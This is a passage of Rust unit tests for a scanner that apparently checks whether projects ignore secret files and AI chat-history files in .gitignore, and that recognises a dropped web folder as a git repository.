            b"target/\n.env*\n!.env.example\n.specstory/\n".as_slice(),
        ),
        (".aider.chat.history.md", long.as_bytes()),
    ]);
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_zip(&bytes).expect("add_zip");
    let report = parse_report(&scanner.finish().expect("finish"));
    let found = gitignore_rule_findings(&report);
    let history = found
        .iter()
        .find(|f| f.rule_id == GITIGNORE_HISTORY)
        .unwrap_or_else(|| panic!("history Finding missing: {:#?}", report.findings));
    assert_eq!(history.status, zwei_core::Status::Fail);
    assert_eq!(history.severity, Severity::Medium);
}

/// The page's folder flow: `select` prunes `.git`, so only its `git_root`
/// tells the Scanner that the folder is a repo.
#[test]
fn web_folder_with_a_git_directory_is_a_repo() {
    let scan = |listing: &[&str]| {
        let listing: Vec<Value> = listing
            .iter()
            .map(|p| json!({ "path": p, "size": 14 }))
            .collect();
        let selected: Value =
            serde_json::from_str(&api::select(&json!(listing).to_string(), "[]", "").unwrap())
                .unwrap();
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        for path in selected["files"].as_array().unwrap() {
            let path = path.as_str().unwrap();
            assert!(!path.starts_with(".git/"), "{path} is pruned");
            scanner.add_file(path, b"const x = 1;\n").expect("add_file");
        }
        if selected["git_root"].as_bool().expect("git_root") {
            scanner.set_git_root();
        }
        parse_report(&scanner.finish().expect("finish"))
    };
    // A dropped folder lists `.git/`, a picked one the files in it.
    for git in [".git/", ".git/HEAD"] {
        let report = scan(&[git, "src/app.js"]);
        let found = gitignore_rule_findings(&report);
        assert_eq!(found.len(), 2, "{git}: {found:#?}");
    }
    for other in ["sub/.git/HEAD", ".github/x.yml", ".gitkeep"] {
        let report = scan(&[other, "src/app.js"]);
        let found = gitignore_rule_findings(&report);
        assert!(found.is_empty(), "{other}: {found:#?}");
    }
}
